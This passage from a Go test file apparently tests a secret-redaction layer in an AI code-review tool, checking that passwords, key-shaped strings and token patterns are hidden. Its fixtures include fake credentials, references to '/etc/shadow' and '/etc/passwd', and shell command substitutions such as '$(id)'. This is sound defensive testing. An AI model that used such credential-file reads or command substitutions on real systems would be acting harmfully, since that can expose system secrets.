			require.Equal(t, held, slices.ContainsFunc(res.Notes, report.HoldsBack), "%s: %s: %v", f.Path, text, res.Notes)
			if !held {
				require.Contains(t, strings.Join(res.Notes, "\n"), " hidden from the code reviewer's model, at "+f.Path+":1. ", text)
			}
		}
	}
}

// What stands behind localhost on the next line can make it the name of another machine.
func TestReview_AnAddressThatCanGoOnHolds(t *testing.T) {
	t.Parallel()
	const js, yaml = "const db = 'postgres://app:rosebud@localhost'", "db: postgres://app:rosebud@localhost"
	for _, c := range []struct {
		file, text string
		held       bool
	}{
		{"a.js", js + "\n  + '.prod.test'", true},
		{"a.js", js + " +\n  '.prod.test'", true},
		{"a.sh", "X='postgres://app:rosebud@localhost'\\\n.prod.test\nY=1", true},
		{"a.py", "db = (\n  'postgres://app:rosebud@localhost'\n  '.prod.test'\n)\nx = 1", true},
		{"a.py", "db = (\n  'postgres://app:rosebud@localhost'\n  f'.{prod}'\n)\nx = 1", true},
		{"a.js", js + "\n  .replace('localhost', prod)", true},
		{"a.js", js + "\n\n\n  .replace('localhost', prod)", true},
		{"a.py", "db = 'postgres://app:rosebud@localhost'\n  % prod", true},
		{"a.js", js + "\n  || prod", true},
		{"a.js", js + "\n  ?? prod", true},
		{"a.js", js + "\n  prod", true},
		{"a.js", js + "\n  or(prod)", true},
		{"a.js", js + "\n  x == prod", true},
		{"a.js", js + "\n  // here\n  + '.prod.test'", true},
		{"a.yaml", yaml + "\n  .prod.test", true},
		{"a.js", "f(\n  'postgres://app:rosebud@localhost'\n)\n  .replace('localhost', prod)", true},
		{"a.js", "f(\n  'postgres://app:rosebud@localhost'\n).replace('localhost', prod)\nx = 1", true},
		{"a.js", "x = {\n  db: 'postgres://app:rosebud@localhost',\n  ...prod,\n}", true},
		{"a.js", "x = [\n  'postgres://app:rosebud@localhost',\n  '.prod.test',\n].join('')", true},
		{"a.js", "x = [\n  'postgres://app:rosebud@localhost',\n  prod,\n].join('')", true},
		{"a.py", "x = connect('postgres://app:rosebud@localhost',\n  host='prod.test')", true},
		{"a.rb", "x = connect('postgres://app:rosebud@localhost',\n  host: 'prod.test')", true},
		{"a.py", "x = {\n  'postgres://app:rosebud@localhost'\n  '.prod.test': 1}", true},
		{"a.js", js + strings.Repeat("\n", 21) + "x = 1", true},

		{"a.js", js + "\nconst x = 1", false},
		{"a.js", js + "\n\n\nx = 1", false},
		{"a.go", "db := \"postgres://app:rosebud@localhost\"\nreturn db", false},
		{"a.sh", "export A='postgres://app:rosebud@127.0.0.1:15432/shop'\nexport B='1'", false},
		{"a.yaml", yaml + "\nname: shop", false},
		{"a.js", "f(\n  'postgres://app:rosebud@localhost'\n)\nconst x = 1", false},
		{"a.js", "x = {\n  db: 'postgres://app:rosebud@localhost',\n  name: 'shop',\n}", false},
		{"a.js", "x = {\n  'db': 'postgres://app:rosebud@localhost',\n  'name': 'shop',\n}", false},
	} {
		sent, res := lineReview(t, nil, change.File{Path: c.file}, c.text)
		require.Contains(t, sent, ":[hidden-", c.text)
		require.Equal(t, c.held, slices.ContainsFunc(res.Notes, report.HoldsBack), "%s: %v", c.text, res.Notes)
	}

	// Of a file that cannot be read only the lines of the change are known, and at the end
	// of a file nothing is.
	for text, held := range map[string]bool{js + "\nx = 1": false, js + "\n\nx = 1": false, js: true, js + "\n": true} {
		f := change.File{Path: "a.js", AddedLines: lines(text, eachLine(text)...)}
		for _, reader := range []fakeFileReader{{}, {content: map[string]string{"a.js": text}}} {
			res, err := reviewWith(&fakeClient{t: t, reply: "[]"}, reader, []change.File{f}, DefaultCaps)
			require.NoError(t, err)
			require.Equal(t, held, slices.Contains(res.Notes, notReviewed+"a.js:1"), "%q: %v", text, res.Notes)
		}
	}
	// A line of the change that is not followed by the next one, and a file that has another
	// line there now.
	require.Empty(t, following(1, map[int]string{1: "a", 3: "c"}, nil))
	require.Empty(t, following(1, map[int]string{1: "a"}, []string{"b", "c"}))
	require.Equal(t, []string{"c"}, following(1, map[int]string{1: "a"}, []string{"a\r", "c"}))
}

// A password that has the shape of a key is one that opens something elsewhere.
func TestReview_AKeyInTheAddressOfThisMachineHolds(t *testing.T) {
	t.Parallel()
	key := "AKIA" + strings.Repeat("ROSE", 4)
	sent, res := lineReview(t, nil, change.File{Path: "a.go"}, `db := "postgres://app:`+key+`@localhost/shop"`+"\nx := 1")
	require.NotContains(t, sent, key)
	require.Contains(t, res.Notes, notReviewed+"a.go:1")
	h, line := newHider(nil), `db := "postgres://app:`+key+`@localhost/shop"`
	require.False(t, h.isHarmless(place{marks: []string{h.mark(key)}}, line, true, []string{"x := 1"}))
	require.True(t, h.isHarmless(place{marks: []string{h.mark("rosebud")}}, strings.ReplaceAll(line, key, "rosebud"), true, []string{"x := 1"}))
}

// Where a line can run or steer something, the same values hold.
func TestReview_NothingIsExcusedWhereALineSteersAProgram(t *testing.T) {
	t.Parallel()
	const variable, place, words = `passwordVariable = "SHOP_PASSWORD"`, "# postgresql://user:password@host/db", `x = ["code", "secret", "digest"]`
	for _, c := range []struct {
		file change.File
		text string
		held bool
	}{
		{change.File{Path: "a.py"}, variable, false},
		{change.File{Path: "a.py"}, place, false},
		{change.File{Path: "a.py", Script: true}, variable, true},
		{change.File{Path: "a.py", WasScript: true}, place, true},
		{change.File{Path: "a.sh"}, place, true},
		{change.File{Path: "a.py"}, words, false},
		{change.File{Path: "a.py", Script: true}, words, true},
		{change.File{Path: "a.yaml"}, place, true},
		{change.File{Path: "a.yml"}, `passwordVariable: "SHOP_PASSWORD"`, true},
		{change.File{Path: "a.conf"}, variable, true},
		{change.File{Path: "a.cfg"}, variable, true},
		{change.File{Path: "a.toml"}, variable, true},
		{change.File{Path: "a.ini"}, variable, true},
		{change.File{Path: "a.tf"}, variable, true},
		{change.File{Path: "Dockerfile"}, place, true},
		{change.File{Path: ".env"}, "PASSWORD_ENV=/etc/passwd\nY=$(date)", true},
	} {
		_, res := lineReview(t, nil, c.file, c.text)
		require.Equal(t, c.held, slices.ContainsFunc(res.Notes, report.HoldsBack), "%s, %v: %v", c.file.Path, c.text, res.Notes)
		require.NotEmpty(t, res.Notes, c.file.Path)
	}
}

// What the run knows to be a secret is one, whatever it looks like.
func TestReview_AKnownSecretHoldsWhateverItLooksLike(t *testing.T) {
	t.Parallel()
	for value, text := range map[string]string{
		"ROSE_BUD_PASSWORD": `const passwordVariable = "ROSE_BUD_PASSWORD"`,
		"/etc/shadow":       `f("password", "/etc/shadow")`,
		"refreshDigest":     `x := []string{"code", "secret", "refreshDigest"}`,
		"rosebudorchard":    "f(\"postgres://app:rosebudorchard@localhost/shop\")\nx := 1",
	} {
		known := redact.New()
		require.True(t, known.Register(value) || known.RegisterWord(value))
		sent, res := lineReview(t, known, change.File{Path: "a.go"}, text)
		require.NotContains(t, sent, value)
		require.Contains(t, res.Notes, notReviewed+"a.go:1", value)
	}
}

// Nothing that stands behind the name of a secret is shown for how it looks: no name, no
// pattern, no path, no statement and no short word. The line around it stays.
func TestReview_NothingBehindTheNameOfASecretIsShown(t *testing.T) {
	t.Parallel()
	for _, c := range []struct{ file, text, left string }{
		{"a.go", "var tokenPattern = regexp.MustCompile(`^[a-z]{1,` + strconv.Itoa(n) + `}$`)", "var tokenPattern = regexp.MustCompile(`#` + strconv.Itoa(n) + `}$`)"},
		{"a.go", "const tokenPattern = `^[a-z]+$`", "const tokenPattern = `#`"},
		{"a.go", "tokenRe := regexp.MustCompile(`^rosebud[-_]?orchard[-_]?token[a-z]`)", "tokenRe := regexp.MustCompile(`#`)"},
		{"a.py", "token_re = re.compile('rosebud ' + r'^[a-z]+$')", "token_re = re.compile('#' + r'#')"},
		{"a.py", "token_re = re.compile(b'rosebud_token')", "token_re = re.compile(b'#')"},
		{"a.py", "token_re = re.compile(rb'rosebud_token' + u'orchard_token' + f'rose_token')", "token_re = re.compile(rb'#' + u'#' + f'#')"},
		{"a.js", "const tokenRe = new RegExp('rosebud_token' + '[a-z]')", "const tokenRe = new RegExp('#' + '#')"},
		{"a.go", "passwordFile := open(\"/etc/passwd\")", "passwordFile := open(\"#\")"},
		{"a.go", "password := f(\"rosebud_orchard_pass\")", "password := f(\"#\")"},
		{"a.go", "password := f(\"ROSEBUD_ORCHARD\")", "password := f(\"#\")"},
		{"a.go", "password := f(\"rosebudhex\")", "password := f(\"#\")"},
		{"a.go", "password := f(\"value\")", "password := f(\"#\")"},
		{"a.go", "token := f(\"rose\")", "token := f(\"#\")"},
		{"a.go", "token := f(\"rose bud\")", "token := f(\"#\")"},
		{"a.go", "token := \"rose\"", "token := \"#\""},
		{"a.go", "passwordSQL := `SELECT rosebud`", "passwordSQL := `#`"},
		{"a.sh", "PASSWORD=$(f '/rosebud' \"-rosebud\" \"rosebud$X\")", "PASSWORD=$(f #)"},
		{"a.dart", "password = f(`rosebud`);", "password = f(`#`);"},
		{"a.go", "password := f(\"!@#$%\")", "password := f(\"#\")"},
		{"a.go", "password := a + \":\" + f(\"-\", b)", "password := a + \":\" + f(\"-\", b)"},
		{"a.js", "password = f(`${a}!!!!${b}:${c}`)", "password = f(`${a}#${b}:${c}`)"},
		{".env", "PASSWORD='!@%^&*!!'", "PASSWORD=#"},
		// On more lines than one, and longer than a call is read.
		{"a.go", "password := f(`rose\nbud`)", "password := f(`#\n#`)"},
		{"a.py", "password = f(\"\"\"rose\nbud\"\"\")", "password = f(\"\"\"#\n#\"\"\")"},
		{"a.py", "password = f('" + strings.Repeat("rose ", 200) + "')", "password = f('#')"},
		{"a.py", "password = \"\"\"rosebud orchard\"\"\"", "password = \"\"\"#\"\"\""},
		{"a.py", "password = '''rosebud\norchard'''", "password = '''#\n#'''"},
		{"a.kt", "val password = \"\"\"rose \"bud\" orchard\"\"\"", "val password = \"\"\"#\"\"\""},
		// What is no text of anybody stays.
		{"a.go", "password := hex.EncodeToString(b, \"base64\", \"utf-8\", \"\")", "password := hex.EncodeToString(b, \"base64\", \"utf-8\", \"\")"},
		{"a.js", "password = f(`${user}`)", "password = f(`${user}`)"},
	} {
		h := newHider(nil)
		clean, ok := h.file(context.Background(), c.file, c.text, nil)
		require.True(t, ok, c.text)
		assert.Equal(t, c.left, marks.ReplaceAllString(clean, "#"), c.text)
		allNamed(t, h, c.file, c.text, clean, nil)
	}
	// Each such line holds the change that wrote it.
	for _, text := range []string{"password := f(\"rosebud_orchard_pass\")", "tokenRe := regexp.MustCompile(`^[a-z]+$`)", "a := []string{\"etc/passwd\", \"/etc/passwd\"}"} {
		sent, res := lineReview(t, nil, change.File{Path: "a.go"}, text)
		require.Contains(t, sent, "[hidden-1]", text)
		require.Contains(t, res.Notes, notReviewed+"a.go:1", text)
	}
}

// What a command is given can be a secret, with quotes or without. The name of the program
// and variables stay, and where nobody can say where the command ends, nothing behind its
// start is shown.
func TestReview_WhatACommandIsGivenIsHidden(t *testing.T) {
	t.Parallel()
	in := []struct{ text, left string }{
		{"decrypt 'hunt3r'", "decrypt #"},
		{"decrypt \"hunt3r\"", "decrypt #"},
		{"decrypt hunt3r", "decrypt #"},
		{"decrypt --password=hunt3r", "decrypt #"},
		{"decrypt -phunt3r", "decrypt #"},
		{"decrypt a, hunt3r; b {hunt3r} | c hunt3r", "decrypt #"},
		{"decrypt \\\n  -k 'hunt3r' \\\n  hunt3r", "decrypt #\n#\n#"},
		{"\n  decrypt 'hunt3r'\n", "\n  decrypt #\n#"},
		{"X=hunt3r decrypt", "#"},
		{"'hunt3r' a", "#"},
	}
	for _, c := range in {
		for _, file := range []string{"a.sh", "a.rb", "a.php"} {
			start, end := "PASSWORD=", ""
			if file == "a.php" {
				start, end = "$password = ", ";"
			}
			cleaned(t, file, start+"`"+c.text+"`"+end+"\ngo(1)", start+"`"+c.left+"`"+end+"\ngo(1)")
		}
		cleaned(t, "a.rb", "password = f(`"+c.text+"`, 'hunt3r')", "password = f(`"+c.left+"`, '#')")
		for _, file := range []string{"a.sh", "a.yml", "Dockerfile", "Makefile"} {
			if file != "a.sh" && strings.Contains(c.text, "\n") {
				continue
			}
			cleaned(t, file, "PASSWORD=$("+c.text+")\ngo 1", "PASSWORD=$("+c.left+")\ngo 1")
		}
		cleaned(t, "a.sh", "PASSWORD=\"$("+c.text+")\"\ngo 1", "PASSWORD=\"$("+c.left+")\"\ngo 1")
		cleaned(t, "a.sh", "PASSWORD=\"`"+c.text+"`\"\ngo 1", "PASSWORD=\"`"+c.left+"`\"\ngo 1")
	}
	for _, c := range []struct{ file, text, left string }{
		// One in another.
		{"a.sh", "PASSWORD=$(a \"$(decrypt \"hunt3r\")\" b)", "PASSWORD=$(a #)"},
		{"a.sh", "PASSWORD=$(a $(decrypt hunt3r) hunt3r)", "PASSWORD=$(a #)"},
		{"a.sh", "PASSWORD=`a \\`decrypt hunt3r\\` hunt3r`", "PASSWORD=`a #`"},
		{"a.rb", "PASSWORD=`a $(decrypt hunt3r)`", "PASSWORD=`a #`"},
		{"a.php", "$password = `a $(decrypt 'hunt3r')`;", "$password = `a #`;"},
		// In the text of a program.
		{"a.py", "run(\"PASSWORD=$(decrypt hunt3r) go\")", "run(\"PASSWORD=$(decrypt #) go\")"},
		{"a.js", "password = $('hunt3r').val()", "password = $('#').val()"},
		// Beside it.
		{"a.sh", "PASSWORD=$(id)hunt3r go", "PASSWORD=$(id)# go"},
		{"a.sh", "PASSWORD=$(id)'hunt3r rose' go", "PASSWORD=$(id)#"},
		{"a.sh", "PASSWORD=\"$(id) hunt3r\" go", "PASSWORD=\"$(id)# go"},
		{"a.sh", "PASSWORD=\"$(id)\"hunt3r go", "PASSWORD=\"$(id)# go"},
		{"a.sh", "PASSWORD=$(id)$(decrypt hunt3r) go", "PASSWORD=$(id)$(decrypt #) go"},
		{"a.sh", "PASSWORD=$(id)hunt3r`decrypt hunt3r` go", "PASSWORD=$(id)#`decrypt #` go"},
		{"a.sh", "PASSWORD=rose$(decrypt hunt3r) go", "PASSWORD=# #) go"},
		{"a.sh", "PASSWORD=a/b$(decrypt hunt3r) go", "PASSWORD=# #) go"},
		{"a.sh", "PASSWORD=rose`decrypt hunt3r` go", "PASSWORD=# #` go"},
		{"a.sql", "ALTER USER a IDENTIFIED BY \"$(decrypt hunt3r)\"", "ALTER USER a IDENTIFIED BY \"$(decrypt #)\""},
		// Without a certain end.
		{"a.sh", "PASSWORD=$(decrypt ')' hunt3r)\ngo hunt3r", "PASSWORD=$(#\n#"},
		{"a.sh", "PASSWORD=$(decrypt \\) hunt3r)", "PASSWORD=$(#"},
		{"a.sh", "PASSWORD=$(decrypt # a)\n hunt3r)", "PASSWORD=$(#\n#"},
		{"a.sh", "PASSWORD=$(case a in a) hunt3r;; esac)", "PASSWORD=$(#"},
		{"a.sh", "PASSWORD=$(decrypt <<E\n)hunt3r\nE\n)", "PASSWORD=$(#\n#\n#\n#"},
		{"a.sh", "PASSWORD=$(decrypt \\\n hunt3r", "PASSWORD=$(#\n#"},
		{"a.sh", "PASSWORD=`decrypt \\\n hunt3r", "PASSWORD=`#\n#"},
		// Nothing is given to it but variables.
		{"a.sh", "PASSWORD=$(cat \"$FILE\" ${X} $1)", "PASSWORD=$(cat \"$FILE\" ${X} $1)"},
		{"a.sh", "PASSWORD=$(cat '$hunt3r')", "PASSWORD=$(cat #)"},
		{"a.sh", "PASSWORD=$(decrypt <<< \"$FILE\")", "PASSWORD=$(decrypt <<< \"$FILE\")"},
		{"a.sh", "X=$(decrypt a)", "X=$(decrypt a)"},
	} {
		cleaned(t, c.file, c.text, c.left)
	}
	// Of some lines of a file nobody knows which quote or bracket belongs to which.
	h := newHider(nil)
	clean, ok := h.file(context.Background(), "a.sh", "PASSWORD=$(decrypt \\\n)\nhunt3r)", []int{1, 5, 9})
	require.True(t, ok)
	require.NotContains(t, clean, "hunt3r")
}

func cleaned(t *testing.T, file, text, left string) {
	t.Helper()
	h := newHider(nil)
	clean, ok := h.file(context.Background(), file, text, nil)
	require.True(t, ok, text)
	assert.Equal(t, left, marks.ReplaceAllString(clean, "#"), file+": "+text)
	allNamed(t, h, file, text, clean, nil)
}

// A text in three quotes ends where nobody can doubt it, and else it goes on to the end.
func TestReview_ATextInThreeQuotesIsHiddenToItsEnd(t *testing.T) {
	t.Parallel()
	for _, q := range []string{`"""`, "''" + "'"} {
		for _, c := range []struct{ file, text, left string }{
			{"a.py", "password = QroseQ\ngo(1)", "password = Q#Q\ngo(1)"},
			{"a.py", "password = f(Qrose\nbudQ, 1)\ngo(1)", "password = f(Q#\n#Q, 1)\ngo(1)"},
			{"a.toml", "password = QroseQ\ngo = 1", "password = Q#Q\ngo = 1"},
			// One quote of its own, also at its end and behind a backslash.
			{"a.py", "password = Qrose U budQ\ngo(1)", "password = Q#Q\ngo(1)"},
			{"a.py", "password = Qrose \\U budQ\ngo(1)", "password = Q#Q\ngo(1)"},
			{"a.kt", "password = QroseUQ\ngo(1)", "password = Q#Q\ngo(1)"},
			// Three behind a backslash, more than three, and none.
			{"a.py", "password = Qrose \\Q budQ\ngo(1)", "password = Q#\n#"},
			{"a.cs", "password = QUrose Q budQU\ngo(1)", "password = Q#\n#"},
			{"a.py", "password = Qrose\nbud\n", "password = Q#\n#\n#"},
			{"a.py", "password = f(Qrose\nbud\n", "password = f(Q#\n#\n#"},
			// What ends one text starts none, and nobody can say so in every language.
			{"a.py", "a = Qpassword: Q\nb = QroseQ", "a = Qpassword: Q#\n#"},
			{"a.toml", "a = Qpassword: Q\npassword = QroseQ", "a = Qpassword: Q#\n#"},
			// Under another name the inside is read like all code.
			{"a.py", "password_url = Qa\npassword = 'rose'\nQ\ngo(1)", "password_url = Qa\npassword = '#'\nQ\ngo(1)"},
			{"a.py", "conf = Qa\npassword = \"rose\"\nQ\ngo(1)", "conf = Qa\npassword = \"#\"\nQ\ngo(1)"},
			{"a.toml", "token_type = Qa\npassword = rose\nQ", "token_type = Qa\npassword = #\nQ"},
		} {
			put := strings.NewReplacer("Q", q, "U", q[:1])
			cleaned(t, c.file, put.Replace(c.text), put.Replace(c.left))
		}
	}
	for _, c := range []struct{ file, text, left string }{
		{"a.js", "passwordType = \"password='rose'\"", "passwordType = \"password='#'\""},
		{"a.go", "granted := \"CREATE USER a PASSWORD '''rose' LOGIN\"", "granted := \"CREATE USER a PASSWORD '#' LOGIN\""},
		{"a.sql", "CREATE USER a PASSWORD '''rose''bud''' LOGIN;", "CREATE USER a PASSWORD '#' LOGIN;"},
		{"a.sql", "SET password = '''rose''bud', a = 1;", "SET password = '#', a = 1;"},
		{"a.sql", "SET password = 'rose''bud', a = 1;", "SET password = '#', a = 1;"},
	} {
		cleaned(t, c.file, c.text, c.left)
	}
	h := newHider(nil)
	clean, ok := h.file(context.Background(), "a.py", "password = \"\"\"rose\n\"\"\"\nbud\n\"\"\"", []int{1, 5, 9, 12})
	require.True(t, ok)
	require.NotContains(t, clean, "bud")
}
